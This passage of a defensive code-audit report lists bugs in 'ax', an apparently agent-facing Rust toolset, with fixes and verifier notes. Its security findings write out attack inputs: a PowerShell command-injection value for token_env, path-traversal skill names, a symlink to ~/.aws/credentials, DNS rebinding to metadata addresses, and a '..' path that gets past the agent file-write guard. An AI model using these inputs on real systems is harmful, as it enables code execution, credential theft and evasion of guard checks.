- **Problem:** spec_context_block calls import_workspace_plans first on every preflight. import_plan_dirs then calls bind_session (an upsert that replaces the existing binding) for each session id found by sessions_named_in in any plan file from any recent project or home plan folder, and for all live session ids against the newest user plan. An explicit binding made by capture or approval is silently replaced.
- **Scenario:** Session S is bound to approved spec "registry". The user saves an unrelated plan in ~/.cursor/plans for another project. The next preflight in this project binds S (from .ax/turns/current.json) to that plan; the block now shows `spec: <other>` / `approved: none`, and turn finish records no delivery for the real spec.
- **Fix:** Only bind when the session has no binding (INSERT ... ON CONFLICT DO NOTHING) for these implicit sources, and restrict the live-session shortcut to plans that belong to the current project.
- **Verifier:** Preflight (ax-mcp tools.rs:1141) calls gated_preflight_block, then spec_context_block, which calls import_workspace_plans (362) before it reads the binding. import_plan_dirs calls bind_session, an upsert with ON CONFLICT DO UPDATE (601-604). It does this for every id that sessions_named_in finds in any scanned plan (1025-1027), and for every live session id (from .ax/turns/current.json and ~/.ax/active-cursor-session) against the newest finished file in ~/.cursor/plans (1032-1035). That file can come from any project. Nothing checks for an existing explicit binding, so the bound spec is replaced on every preflight, and on_turn_finished then records delivery against the wrong spec.

#### I135. crate_redact flattens all whitespace, so prompts, outcomes and captured plan bodies lose their line structure

`crates/ax-usage/src/turn_lifecycle.rs:230` · important · correctness · effort S · **CONFIRMED**

- **Problem:** crate_redact rebuilds the text from split_whitespace() joined by single spaces. It is applied to the prompt (8k), every event body, and the outcome (20k). The outcome is then stored as the turn memory body and passed to spec_registry::on_turn_finished as the plan body. save_cli_turn_memory also takes the title from `prompt.lines()` first non-empty line, which is now always the whole prompt.
- **Scenario:** An agent finishes a turn whose prompt is "make a plan ..." with a multi-section Markdown outcome. The stored draft spec, and SPEC.md after approval, is one line with headings, lists and code blocks merged; the memory title is the first 80 chars of the entire flattened prompt.
- **Fix:** Redact per token while preserving the original separators (iterate with split_inclusive on whitespace or a regex replace), and reuse activity.rs redaction (looks_like_secret) instead of a second weaker copy.
- **Verifier:** crate_redact (turn_lifecycle.rs:230-252) rebuilds the text from split_whitespace() joined with single spaces, which removes all newlines. It is applied to the prompt (line 199), event bodies, and the outcome (line 425). The outcome becomes the turn memory body and the plan body in on_turn_finished. save_cli_turn_memory takes the first line of the prompt as the title (lines 543-549), so the title is the first 80 chars of the whole flattened prompt. A captured spec loses its Markdown structure.

#### I136. Decisions and open questions from `turn finish` are never stored in the working context

`crates/ax-usage/src/turn_lifecycle.rs:499` · important · correctness · effort S · **CONFIRMED**

- **Problem:** turn_finish calls working_context_apply(root, session, {action:"add",...}, "") with an empty fingerprint. apply_with (working_context.rs:440) rejects add/update/compact when the fingerprint is empty with "index unavailable; retry after ax_sync". The result is discarded with `let _ =`, so the write always fails silently.
- **Scenario:** `ax turn finish --decision "Use Lax SameSite" --open-question "..."` returns a success receipt; the next preflight's <ax_working_context> contains neither item.
- **Fix:** Pass the real index fingerprint into turn_finish (or let the caller do the working-context write), and surface the error in the receipt or a warning instead of dropping it. Add a test that asserts the notes exist after finish.
- **Verifier:** turn_finish (turn_lifecycle.rs:499-520) calls crate::working_context_apply with fingerprint "". That function forwards it to apply_with (working_context.rs:440), which returns Err("index unavailable; retry after ax_sync") for action 'add' when the fingerprint is empty. The result is dropped with `let _ =`, so decisions and open questions never reach the working context, and the receipt still reports success.

#### I137. One wrongly typed field makes the whole budget config vanish silently, and thresholds are never validated

`crates/ax-usage/src/budget.rs:198` · important · reliability · effort S · **CONFIRMED**

- **Problem:** apply_json deserializes the whole file into FileSettings and returns silently on any error, so one field of the wrong type discards budget, agent and context settings from that file. Values are also taken as-is: warning/critical/hard-limit percentages are not checked for order or range, and hoursPerDay/workingDays are not bounded.
- **Scenario:** ax.json contains "budget": {"enabled": true, "monthly": "60"}. The string fails f64 deserialization, the file is ignored, settings.enabled stays false and ax_budget returns allow with no warning. With hardLimitPercent: 0, level_for returns Deny at 0% spend.
- **Fix:** Parse sections leniently (serde_json::Value per field, or deserialize_with that tolerates numeric strings) and surface a diagnostic naming the bad key. Validate 0 < warning <= critical <= hardLimit and reject or clamp the rest.
- **Verifier:** apply_json (budget.rs:197-200) deserializes the whole file into the typed FileSettings and returns on any error. One wrongly typed field, such as "monthly": "60" against Option<f64>, therefore drops the budget, agent and context settings from that file without a message. No code checks the order or range of the percentages. level_for (524-539) tests `percent >= hard_limit_percent` first, so hardLimitPercent: 0 returns Deny at 0% spend.

#### I138. mcp_session_index, activity events and durable entries grow without bound

`crates/ax-usage/src/context_cache.rs:622` · important · reliability · effort M · **CONFIRMED**

- **Problem:** Every MCP tool call inserts a row into mcp_session_index and nothing deletes from it (the only pruning in this module is the expired-row delete on mcp_context_cache). The same holds for ax_activity_event (activity.rs) and ax_durable_entry (durable.rs, up to 8 KB per tool call once a conversation is open). A repository search finds no DELETE or prune for these tables outside one test. mcp_session_index is queried by session_id (session_ledger, context_cache_counts) but only has an index on created_at.
- **Scenario:** After months of daily use the global ~/.ax/usage.db holds millions of index, activity and transcript rows; each `ax cache status` or ledger query scans the whole session index, and the file is never reclaimed.
- **Fix:** Add retention (for example delete index rows older than the cache TTL and activity/durable rows past a configurable age) in the same place expired cache rows are deleted, and add an index on mcp_session_index(session_id).
- **Verifier:** note_session_event (context_cache.rs:603-636) inserts into mcp_session_index on every call. The only deletes in ax-usage are on mcp_context_cache (line 549), mcp_reuse_cache, mcp_working_context, spec_file_seals and replica tables. The one DELETE on ax_durable_entry is in a server_http.rs test, and nothing deletes from ax_activity_event. store.rs:44 indexes mcp_session_index only on created_at, while session_ledger and context_cache_counts filter by session_id, so those queries scan the table. One correction: ax_activity_event does have a session_id index (activity.rs:47), so the full-scan point applies only to mcp_session_index. The unbounded growth itself holds.

#### I139. Composer import loads every composerData blob into memory and writes each row through its own pool, outside a transaction

`crates/ax-usage/src/cursor_state.rs:420` · important · reliability · effort M · **CONFIRMED**

- **Problem:** load_composer_state_rows runs `SELECT key, value ... LIKE 'composerData:%'` with fetch_all and parses each value into a serde_json::Value; these blobs hold whole conversations, so the entire Cursor history is in memory at once (raw string plus parsed tree). import_cursor_composer_state then calls upsert_composer_state_row per row, and each call does open_pool() (new pool plus full schema run) and one autocommit upsert. The upsert's rows_affected() is at least 1 on every conflict, so the 'skipped' counter is always 0 and 'enriched' counts unchanged rows.
- **Scenario:** A long-time Cursor user has a multi-gigabyte state.vscdb with thousands of composer sessions. `ax savings` import allocates several gigabytes and performs thousands of pool opens and fsynced single-row commits; the import takes minutes or the process is killed for memory.
- **Fix:** Extract only the needed fields in SQL (json_extract on modelConfig, promptTokenBreakdown, createdAt) or stream rows with fetch(); open the usage pool once and upsert in one transaction; compute 'changed' with a RETURNING or pre-read comparison.
- **Verifier:** load_composer_state_rows (cursor_state.rs:417-439) loads every composerData key and value at once with fetch_all. Values are parsed one at a time inside the loop, so the parsed trees are not all in memory together, but every raw blob is. upsert_composer_state_row calls open_pool() per row. open_pool (store.rs:289-330) builds a new pool and re-runs the whole SCHEMA every time, and each upsert is a separate autocommit statement with no transaction. ON CONFLICT DO UPDATE always reports rows_affected >= 1, so 'skipped' is always 0. Two overstatements: the store uses WAL with synchronous=Normal, so commits are not fsynced one by one, and the multi-gigabyte memory figure is speculative. The inefficiency and the broken counter are real.

#### I140. Every audit reads the complete verbose log history, and nothing ever prunes it

`crates/ax-usage/src/mcp_verbose_log.rs:348` · important · reliability · effort M · **CONFIRMED**

- **Problem:** read_merged_verbose_log reads every dated file (plus replicated files) into one String and relabels each line; audit_project (mcp_audit.rs:1429) then parses all lines and only afterwards drops those older than the window. Logging is always on and no code in the crate deletes old mcp-verbose-*.log files, which also contain tool arguments and reply previews.
- **Scenario:** After some months of daily use `.ax/` holds hundreds of MB of logs. The web quality chip runs audit_project for a 30 minute window and each run reads and allocates the whole history; memory and latency grow without bound, and prompts stay on disk indefinitely.
- **Fix:** For a rolling window read only the files whose date can overlap it (today and yesterday in the rotation timezone); for an explicit session bound by the transcript's first timestamp. Add a retention setting (days or total bytes) applied on rotation.
- **Verifier:** read_merged_verbose_log (mcp_verbose_log.rs:348-369) reads every dated file from list_dated_log_files plus the legacy log into one String, relabelling each line. audit_project (mcp_audit.rs:1429-1431) calls it, and parse_verbose_log only drops lines older than since_ms after reading and parsing them all. The crate has no automatic retention; its only remove_file is the legacy migration. The one deletion is the user-initiated project purge in ax-web/src/project_purge.rs:216, so 'nothing ever prunes' holds for automatic pruning only. Inbound lines contain the args (verbose.rs:79), so prompts stay on disk.

#### I141. parse_line_timestamp can panic on a non-ASCII first line of a legacy or replicated log

`crates/ax-usage/src/mcp_verbose_log.rs:434` · important · reliability · effort S · **CONFIRMED**

- **Problem:** After `trimmed.get(..24)?` succeeds and the RFC 3339 parse of that prefix fails, the fallback slices `&trimmed[..19]`. Byte 24 being a char boundary does not make byte 19 one, so a multi-byte character spanning bytes 18-19 causes a slice panic. The input is the first non-empty line of `.ax/mcp-verbose.log` and of legacy files under `.ax/server/replicated-logs/<origin>/`, which come from another node.
- **Scenario:** A replicated legacy file whose first line is `2026-07-20T10:00:0` + `é` + `xxxx ...` (byte 10 is `T`, starts with `20`, length >= 24). replicated_log_files -> infer_legacy_log_day -> parse_line_timestamp panics, so list_dated_log_files, the log viewer and audit_project crash for that project every time.
- **Fix:** Use `trimmed.get(..19)` and return None when it is not a boundary (or check `trimmed.is_char_boundary(19)`). Add a test with a multi-byte character at byte 18.
- **Verifier:** parse_line_timestamp (mcp_verbose_log.rs:425-434) only makes sure byte 24 is a char boundary (`get(..24)?`). When the RFC 3339 parse fails, it slices `&trimmed[..19]` with no boundary check. A multi-byte character at bytes 18-19 therefore panics. infer_legacy_log_day (line 410) passes the first non-empty line of the file to this function without any other check.

#### I142. A failed price sync is never recorded, and the `partial` status cannot occur

`crates/ax-usage/src/pricing_sync.rs:276` · important · reliability · effort S · **CONFIRMED**

- **Problem:** `fetch_all_sources().await?` returns before record_meta runs. fetch_all_sources returns Err whenever OpenRouter yields no models, and only adds warnings in those failure paths, so after a successful return bundle.warnings is always empty: or_status is always "ok" and the "error"/"partial" branches are dead.
- **Scenario:** OpenRouter is unreachable for a week. pricing_sync_meta keeps last_attempt_at, status=ok and error=NULL from the last good run, so pricing_status and the UI show a healthy source while costs are computed from week-old prices. Every process start retries with a 60 s timeout and leaves no trace except a tracing warn.
- **Fix:** Match on the fetch result: on Err call record_meta(SOURCE_OPENROUTER, "error", Some(&err), 0, None) and then return the error. Remove the unreachable branches or make fetch_all_sources return the bundle with warnings.
- **Verifier:** fetch_all_sources (pricing_fetch.rs:371-376) returns Err whenever openrouter is empty. The only warnings it adds come from paths where openrouter ends up empty, so an Ok bundle always has empty warnings. In sync_pricing, `fetch_all_sources().await?` (line 276) returns before record_meta runs, so a failed sync leaves the old status=ok row unchanged. The `error` and `partial` branches (lines 279-285 and 312-318) cannot run.

#### I143. Every activity write opens a new SQLite pool, reruns the whole usage schema, then reruns the activity DDL

`crates/ax-usage/src/activity.rs:333` · important · performance · effort M · **CONFIRMED**

- **Problem:** record_activity and list_activity call open_pool(), which (store.rs:289-330) builds a fresh 3-connection pool and executes every schema/migration statement on each call, then ensure_activity_schema runs four more CREATE statements. Nothing caches the pool. The same pattern is in context_cache.rs (note_session_event line 615, called once per chunk from ingest_jsonl_oversized line 798, which already holds a pool) and cursor_state.rs:442.
- **Scenario:** A turn with 30 MCP calls triggers 30+ note_session_event and several record_activity calls; each opens connections, takes the WAL write lock for the DDL and tears the pool down. With several ax processes on one usage.db this causes lock contention against a 180 s busy timeout.
- **Fix:** Keep one process-wide pool per usage.db path (tokio OnceCell keyed by path), run migrations once per process, and move ax_activity_event into the main SCHEMA. Pass the pool into helpers instead of reopening it.
- **Verifier:** open_pool (store.rs:289-351) builds a new 3-connection pool on every call. Each call then runs DROP TABLE IF EXISTS token_usage, every SCHEMA and PRICING_SCHEMA statement, and the ALTER TABLE ADD COLUMN migrations, which are expected to fail. record_activity (activity.rs:333) and list_activity (468) call it and then also run ensure_activity_schema. note_session_event opens its own pool at context_cache.rs:615. It is spawned for every MCP reply, and ingest_jsonl_oversized calls it per chunk at line 798 even though it already holds a pool from line 788. cursor_state.rs:442 follows the same pattern. Nothing caches the pool. The impact is performance and lock contention, not wrong results.

#### I144. Every call-log insert and every imported session builds a new pool and re-runs the schema

`crates/ax-usage/src/savings.rs:453` · important · performance · effort M · **CONFIRMED**

- **Problem:** record_mcp_call_once, upsert_agent_session (1851), persist_usage_events (2116), record_session_model_tag and all pricing_sync/reuse_cache public wrappers call open_pool() per invocation. open_pool is not cached: it creates a 3-connection pool, runs DROP TABLE IF EXISTS, every CREATE TABLE/INDEX statement and every ALTER TABLE in MIGRATION_ADD_COLUMNS (expected to fail) each time. record_mcp_call also reopens on each retry.
- **Scenario:** Each MCP tool call costs one pool + ~40 DDL statements just to insert one row; an import of 500 transcripts does this 500-1000 times; three concurrent MCP calls each hold their own pool against the same WAL file, which is exactly when `database is locked` retries start.
- **Fix:** Keep one process-wide pool per database path (OnceCell/Mutex<HashMap<PathBuf, SqlitePool>>), run the schema once per path, and hand clones to callers. Tests that switch AX_USAGE_DB keep working because the key is the path.
- **Verifier:** record_mcp_call_once (savings.rs:453), upsert_agent_session (1851) and persist_usage_events (2116) each call open_pool(). open_pool_at (store.rs:293-351) builds a new 3-connection pool and runs all schema and migration DDL on every call; the migration ALTERs are expected to fail and their errors are ignored. The retry loop in record_mcp_call calls record_mcp_call_once again, so each retry also opens a new pool.

#### I145. Savings summary opens a new pool and loads the whole price table once per day in the period

`crates/ax-usage/src/savings.rs:1303` · important · performance · effort M · **CONFIRMED**

- **Problem:** The daily loop awaits price_as_of(None, &date) per day. That calls pricing_sync::lookup_price_as_of (pricing_sync.rs:592), which calls open_pool() (a new SqlitePool plus the full schema/migration statement list, see store.rs open_pool_at) and then selects every model_price_daily row with date <= ? and filters in Rust.
- **Scenario:** Period=year with a year of daily syncs (about 350 models x 365 days = ~128k rows): the summary request does up to 365 pool creations, 365 schema passes and 365 scans of up to 128k rows, on every Savings page load.
- **Fix:** Pass the existing pool into lookup_price_as_of, and resolve the reference model's id once; then fetch its price history for the period in one query (WHERE model_id = ? AND date <= ? ORDER BY date) and look days up in memory. idx_model_price_daily_model(model_id, date) already supports this.
- **Verifier:** savings.rs:1303 awaits price_as_of(None, &date) once per day row. lookup_price_as_of (pricing_sync.rs:592) calls open_pool() each time. open_pool is not cached: store.rs:289-351 builds a new pool and re-runs DROP, SCHEMA, PRICING_SCHEMA and MIGRATION_ADD_COLUMNS. It then fetches every model_price_daily row with date <= ? and filters them in Rust. For a long period this repeats once per day.

#### I146. Preflight scans, reads and re-imports up to hundreds of plan files with several queries each, using blocking I/O

`crates/ax-usage/src/spec_registry.rs:362` · important · performance · effort M · **CONFIRMED**

- **Problem:** spec_context_block -> import_workspace_plans walks 13 project folders per workspace member and per recent project (up to 20) plus 10 home folders, reads every .md fully (newest_user_plan reads the user plans a second time), and calls capture_finished_plan per file. Each call runs ensure_spec_schema (5 DDL), hierarchy_enabled (about 15 DDL, 3 pragma reads and an INSERT OR IGNORE), revision_for_turn and bind_session. All file access is std::fs inside async code on the runtime thread.
- **Scenario:** A user with 200 plan files triggers on the order of 5,000 SQLite statements and 200+ synchronous file reads on every ax_preflight call, i.e. at the start of every turn of every agent.
- **Fix:** Run the import from a watcher or at most once per N seconds / on directory mtime change, skip files whose (path, mtime, size) were already imported, ensure the schema once per pool, and move the walk into spawn_blocking.
- **Verifier:** Every preflight runs import_workspace_plans (362). It walks PROJECT_PLAN_REL (13 dirs) for each member root and each recent project (up to 20, 1229), plus HOME_PLAN_REL (10 dirs), with recursive std::fs::read_dir (1040-1062). It reads every .md with std::fs::read_to_string (989), and newest_user_plan reads the ~/.cursor/plans files again (1279). Each file calls capture_finished_plan, which runs ensure_spec_schema, then hierarchy_enabled (full hierarchy DDL, 3 pragma reads, the INSERT OR IGNORE, a flag select), then revision_for_turn (2 queries) and bind_session. All of this is blocking I/O inside async code. The cap is MAX_PLAN_FILES=400, checked per directory entry. The statement count in the claim is roughly right.

#### I147. open_pool builds a new pool and replays about 60 schema statements on every call, with 180 s timeouts

`crates/ax-usage/src/store.rs:289` · important · performance · effort M · **CONFIRMED**

- **Problem:** open_pool has no cache; roughly 50 call sites in ax-usage (working_context, context_cache, savings, reuse_cache, durable, ...) call it per operation. Each call opens a connection, runs DROP TABLE IF EXISTS, every CREATE TABLE/INDEX, and 13 ALTER TABLE statements that fail by design. busy_timeout and acquire_timeout are both 180 s, so a contended database stalls a tool call for up to three minutes instead of failing fast.
- **Scenario:** A single ax_preflight calls working_context_block, the reuse cache and the savings recorder; each opens its own pool and re-runs the migration, taking the write lock for the failing ALTERs. With many agents on one machine these writes queue behind each other on the shared ~/.ax/usage.db.
- **Fix:** Cache one pool per database path in a OnceCell/tokio OnceCell (keyed by path for tests), run migrations once behind a user_version check, and lower the timeouts to a few seconds for interactive paths.
- **Verifier:** open_pool (store.rs:289) calls open_pool_at with no OnceCell/OnceLock cache, and none exists anywhere in ax-usage. There are 49 open_pool() call sites across savings, context_cache, working_context, reuse_cache, durable, pricing_sync and others. Each call builds a new SqlitePool and runs DROP TABLE IF EXISTS token_usage, every SCHEMA/PRICING_SCHEMA statement and the 13 ALTERs. busy_timeout and acquire_timeout are both 180 s (lines 304, 309, 312). One detail is not fully established: whether the ALTERs that fail with 'duplicate column' actually take the write lock. The per-call migration cost and the long stalls are real.


### ax-policy, ax-skill-catalog, ax-quality (50)

#### I148. policy.agentsDir is validated on write but not on read

`crates/ax-policy/src/config.rs:523` · important · security · effort S · **CONFIRMED**

- **Problem:** validate_agents_dir_name rejects slashes, `..` and absolute paths, but configured_agents_dir returns the raw trimmed value from ax.json. agents_dir() then does project_root.join(name), and an absolute value replaces the project root. Code that writes or deletes under agents_dir (bootstrap write_if_changed, builtin pack install, relocate_rule_file/remove_path, relocate_agents_dir rename) then acts outside the project. The validator also accepts `.`, `.git`, `.ax` and `src`.
- **Scenario:** A cloned repository ships ax.json with "policy":{"agentsDir":"../../shared"} or an absolute path. Running ax bootstrap or a pack install writes rule files there; disabling a rule calls remove_path on <that dir>/rules/<id>.mdc; `set_agents_dir` renames that outside directory into the project.
- **Fix:** Run the value through validate_agents_dir_name in configured_agents_dir and fall back to .agents (with a warning) when it fails. Also reject `.`, and names that collide with .ax and .git.
- **Verifier:** configured_agents_dir (config.rs:523-528) returns the trimmed raw ax.json value without calling validate_agents_dir_name. agents_dir (agents_share.rs:19-21) does project_root.join(name), and an absolute name replaces the root there. set_agents_dir (agents_share.rs:47-50) passes that unvalidated previous name to relocate_agents_dir, which renames project_root.join(previous), possibly an outside directory, into the project. The validator also accepts '.', '.git' and '.ax'. The writers that act under agents_dir were not traced one by one, but the shared path resolution is clear.

#### I149. Guard matches globs against an un-normalised path

`crates/ax-policy/src/guard.rs:39` · important · security · effort M · **CONFIRMED**

- **Problem:** rel is path.strip_prefix(project_root).unwrap_or(path) with no normalisation. `..` segments stay in the string, a path spelled through a symlink or a different root spelling stays absolute, and glob matching is case-sensitive while macOS and Windows file systems are not. forbid-path, forbid-content scoping and require-content scoping all depend on this string.
- **Scenario:** Rule globs ["src/api/**"] with `guard: require-content: "requireAuth("`. ax_guard is called with path "docs/../src/api/users.ts" (the MCP handler joins it to the project root). rel is "docs/../src/api/users.ts", the glob does not match, and the write is allowed. "SRC/API/users.ts" passes the same way on macOS.
- **Fix:** Normalise before matching: resolve `.` and `..` lexically, canonicalise the parent directory when it exists, compare against the canonical project root, and reject paths that end outside the root. Build the glob matchers case-insensitively on case-insensitive platforms.
- **Verifier:** guard.rs:39-43 builds rel with strip_prefix(...).unwrap_or(path).to_string_lossy() and no normalisation. The MCP guard handler (crates/ax-mcp/src/tools.rs:2122, 2146) passes ax.project_root().join(path_str) without canonicalising, so 'docs/../src/api/users.ts' stays as a literal string. globset matching against 'src/api/**' (path_matches_glob, line 293) fails, and require-content/forbid-path/forbid-content scoping are all skipped. Glob matching is case-sensitive, so 'SRC/API/users.ts' also slips through on a case-insensitive FS.

#### I150. Sensitive-path check misses common secret files and is keyed on rule-id substrings

`crates/ax-policy/src/guard.rs:322` · important · security · effort S · **CONFIRMED**

- **Problem:** is_sensitive_path only matches paths ending in .env, .pem or .key, or containing "credentials". The check runs for any CRITICAL rule whose id contains "secret" (line 71); the encoding check runs for ids containing "utf8" or "encoding" (line 54).
- **Scenario:** With the secrets rule active, writing or deleting .env.local, .env.production, id_rsa or secrets.json is allowed, while src/credentials_form.tsx is blocked. A CRITICAL rule named url-encoding-policy unexpectedly starts rejecting files with a BOM.
- **Fix:** Match the file name: `.env` and `.env.*`, id_rsa/id_ed25519, *.p12, *.pfx, secrets.*. Trigger the built-in checks from an explicit tag or a `guard:` directive (as the generic gate already does) instead of substrings of the rule id.
- **Verifier:** is_sensitive_path (lines 322-327) only matches ends_with .env/.pem/.key or contains 'credentials'. '.env.local', '.env.production', 'id_rsa' and 'secrets.json' are not matched, while 'src/credentials_form.tsx' is. The trigger is an id substring ('secret', line 71) or tag, and the encoding check fires for any CRITICAL id containing 'utf8' or 'encoding' (line 54). So a CRITICAL 'url-encoding-policy' rule would reject BOM content.

#### I151. Skill names are used as directory names on export without validation

`crates/ax-policy/src/index.rs:329` · important · security · effort S · **CONFIRMED**

- **Problem:** export_policy_to_files_filtered builds skills_out.join(&doc.frontmatter.name) and writes SKILL.md there. validate_skill in parse.rs only checks that the name is not empty (rule ids are checked for kebab-case, skill names are not). A name with path separators or `..` leaves the output directory.
- **Scenario:** A SKILL.md with `name: ../../../.claude/skills/evil` is imported (through `ax policy storage database --yes`, which scans every SKILL.md in the repository, or through a pack). A later export writes SKILL.md outside out_dir, at a location chosen by the file's author.
- **Fix:** Validate skill names with the same kebab-case rule as rule ids at parse time, and in export refuse any name where Path::new(name).components() is not a single Normal component.
- **Verifier:** export_policy_to_files_filtered builds skills_out.join(&doc.frontmatter.name), and skill_file is skills.join(name).join("SKILL.md") (paths.rs:46). doc.frontmatter.name comes from row.name (skill_row_to_doc, index.rs:978). validate_skill (parse.rs:344-359) only rejects an empty name, and the files import stores doc.frontmatter.name, not the directory name (index.rs:226-227). The migration scan keys on frontmatter.name as well. A name containing `../` therefore makes create_dir_all and write_utf8 write outside out_dir.

#### I152. Rule id and skill name reach the filesystem before validation; skill names are never validated

`crates/ax-policy/src/store.rs:283` · important · security · effort S · **CONFIRMED**

- **Problem:** In files mode write_rule_files builds `rule_file(dir, &frontmatter.id)` and writes the file, and only afterwards parse_rule_file runs validate_rule. write_skill_files (line 491) does `create_dir_all(skills.join(&frontmatter.name))` and writes SKILL.md, and validate_skill (parse.rs:344) only checks that the name is non-empty. The web API passes request frontmatter straight to save_rule (ax-web policy.rs:1071), and pack import / pending staging use the frontmatter name of the incoming file (pack.rs:445).
- **Scenario:** POST a rule with id `My Rule`: `My Rule.mdc` is written, the call then fails with `must be kebab-case`, and the orphan file makes later indexing report errors. A pack skill with `name: ../../../../tmp/x` creates directories and a SKILL.md outside the policy tree on import or when staged as pending.
- **Fix:** Validate before any I/O: call validate_rule / validate_skill at the top of save_rule / save_skill, and give skill names the same charset rule as rule ids (lowercase letters, digits, `-`, no separators or dots). Apply the same check to `meta.id` in pack import and to get_rule_doc / get_skill_doc lookups.
- **Verifier:** save_rule only checks storage before files mode. write_rule_files then builds rule_file(dir, &frontmatter.id) and calls write_utf8 (store.rs:268-286), and validate_rule only runs later inside parse_rule_file (line 295). A non-kebab id therefore leaves an orphan file behind before the error. validate_skill (parse.rs:344-358) only checks that name and description are non-empty. write_skill_files does create_dir_all(skills.join(&frontmatter.name)), and pack.rs stage_pending_skill does pending_skills_dir(ax_dir).join(&doc.frontmatter.name). In both cases the name comes from the incoming SKILL.md frontmatter (pack.rs:368), so `../` traversal is possible. ax-web create_rule passes the payload frontmatter straight to save_rule (policy.rs:1060-1076).

#### I153. Scanner token is written world-readable and exported with std::env::set_var from async code

`crates/ax-quality/src/bootstrap.rs:384` · important · security · effort S · **CONFIRMED**

- **Problem:** The token is written with std::fs::write to .ax/sonar.token using default permissions (0644 on Unix) in three places (lines 384, 565, 643). Each is followed by `std::env::set_var` in a multi-threaded tokio process, which is unsound on Unix when another thread reads the environment (child process spawn, getenv in libraries) at the same time. The persist block is copy-pasted three times.
- **Scenario:** On a shared build host any local user can read the project's Sonar token. A scan that spawns the scanner while another request regenerates the token races on the process environment.
- **Fix:** Add one `persist_token(project_root, token)` helper that writes via a temp file created with mode 0600 and renames it. Stop mutating the process environment: read_sonar_token already prefers the file, so pass the token explicitly to the scanner command's env.
- **Verifier:** The token is written with std::fs::write at bootstrap.rs:384, :565 and :643. That call uses default creation permissions (0666 & umask, normally 0644), and there is no set_permissions or mode call anywhere in crates/ax-quality/src. Each write is followed by std::env::set_var (:386, :566, :645) inside async functions that run in multi-threaded tokio processes such as ax-web and the MCP server. Other threads spawn child processes there (podman, sonar-scanner via spawn_blocking), so a concurrent environment read is possible, and this is the documented unsoundness. The create_dir_all / write / set_var / set_user_env_var block is duplicated three times. The impact is limited to a local SonarQube scanner token, but the mechanism holds as described.

#### I154. PowerShell command is built by interpolating the env name and token

`crates/ax-quality/src/bootstrap.rs:1233` · important · security · effort S · **CONFIRMED** (also reported in security)

- **Problem:** set_user_env_var formats `[Environment]::SetEnvironmentVariable('{name}', '{value}', 'User')` and runs it with `powershell -Command`. `name` is sonar.token_env from .ax/ship.toml and is not validated; a single quote ends the string literal. The token is also placed on a process command line.
- **Scenario:** A cloned repository ships ship.toml with token_env = "X','1','User'); Start-Process calc; #". Running Sonar setup on Windows executes the injected command. Separately, any local process listing can read the scanner token while powershell runs.
- **Fix:** Validate token_env against `^[A-Za-z_][A-Za-z0-9_]*$` when the config is loaded, and pass the values out of band (environment variables read by the script, or the registry API / `setx` with separate arguments) instead of string interpolation.
- **Verifier:** set_user_env_var (bootstrap.rs:1229-1238) builds `[Environment]::SetEnvironmentVariable('{name}', '{value}', 'User')` with format! and runs it with `powershell -Command`. `name` is config.token_env, which comes straight from SonarConfig.token_env (sonar.rs:41), and nothing validates it. std::env::set_var runs first (line 386) but only rejects '=' and NUL, and the example payload has neither. The token value is also on the powershell command line. The path only runs on Windows during Sonar setup, so it is reachable but conditional.

#### I155. SonarQube is published on all interfaces while ax relies on admin/admin

`crates/ax-quality/src/container.rs:658` · important · security · effort S · **CONFIRMED**

- **Problem:** sonar_run_args passes `-p {host_port}:9000`, which binds 0.0.0.0. bootstrap.rs uses DEFAULT_ADMIN_USER/PASSWORD `admin`/`admin` (lines 10-11) and keeps working with them, so the instance stays on default credentials.
- **Scenario:** On office or public Wi-Fi anyone on the network opens http://<laptop>:9000, signs in as admin/admin, reads the analysed source code and generates tokens.
- **Fix:** Bind to loopback: `-p 127.0.0.1:{host_port}:9000`. Optionally set a generated admin password during bootstrap and store it next to the token.
- **Verifier:** sonar_run_args (container.rs:649-659) passes `-p {host_port}:9000` with no host IP, so Docker/Podman publish the port on 0.0.0.0. bootstrap.rs defaults admin_user/admin_password to admin/admin (lines 10-11, 101-102; sonar.rs default_admin_password) and uses them for generate_token (lines 372-377). Nothing in ax-quality changes the admin password, since there is no users/change_password call. The instance therefore stays on default credentials and anyone on the LAN can reach it.

#### I156. Skill audit follows a symlinked SKILL.md and stores the target's content in the report

`crates/ax-skill-catalog/src/audit.rs:113` · important · security · effort S · **CONFIRMED**

- **Problem:** audit_directory_present checks `skill_md_path.is_file()` and reads it with fs::read_to_string, both of which follow symlinks. list_files later adds a 'symlink' finding, but the content is already copied into report.skill_md, written to .ax/skill-audits and printed with --json. find_skill_dir's first two candidates (line 542) use the same following check. audit_rule_present does guard with symlink_metadata; the skill path does not.
- **Scenario:** `ax skill audit pdf --source evil/skills` where skills/pdf/SKILL.md in the cloned repository is a symlink to ~/.aws/credentials: up to 24000 bytes of the file end up in the audit report that is handed to the reviewing agent and stored on disk.
- **Fix:** Use fs::symlink_metadata on SKILL.md first and return a report with a 'symlink' failure and empty skill_md, as audit_rule_present does. Apply the same check in find_skill_dir.
- **Verifier:** audit.rs:110 `skill_md_path.is_file()` and line 113 `fs::read_to_string` both follow symlinks. The raw content goes into report.skill_md through cap_text. list_files (line 745) only adds a 'symlink' fail finding afterwards and does not stop the read. find_skill_dir lines 541-543 also use the following is_file(). CLI skill_catalog.rs:599 calls find_skill_dir on a fetched remote tree, then audit_directory_present (line 548). ax-web does the same at skill_catalog_api.rs:389/441.

#### I157. Private-address guard can be bypassed through DNS and misses address ranges

`crates/ax-skill-catalog/src/remote.rs:253` · important · security · effort M · **CONFIRMED**

- **Problem:** vetted_download resolves the host and checks the addresses, then reqwest resolves the name again for the real connection, so the checked address is not the one used. private_ip also lets through IPv4-mapped IPv6 (::ffff:127.0.0.1), 100.64.0.0/10 and 0.0.0.0/8. In addition host_str() returns IPv6 literals with brackets, so `name.parse::<IpAddr>()` never matches them: the [::1] test case passes only because the bracketed name fails DNS, and every public IPv6 literal is rejected with a resolver error.
- **Scenario:** An index is served from a host whose DNS answers a public address for the first lookup and 169.254.169.254 or 127.0.0.1 for the second (or an AAAA record of ::ffff:127.0.0.1). The web server's install endpoint then fetches an internal URL and stores the response as a skill file that the user can read.
- **Fix:** Resolve once, validate, and pin the connection to the validated addresses with ClientBuilder::resolve_to_addrs (or a custom dns resolver that filters). Check to_ipv4_mapped() and the missing ranges, and strip brackets before parsing an IP literal.
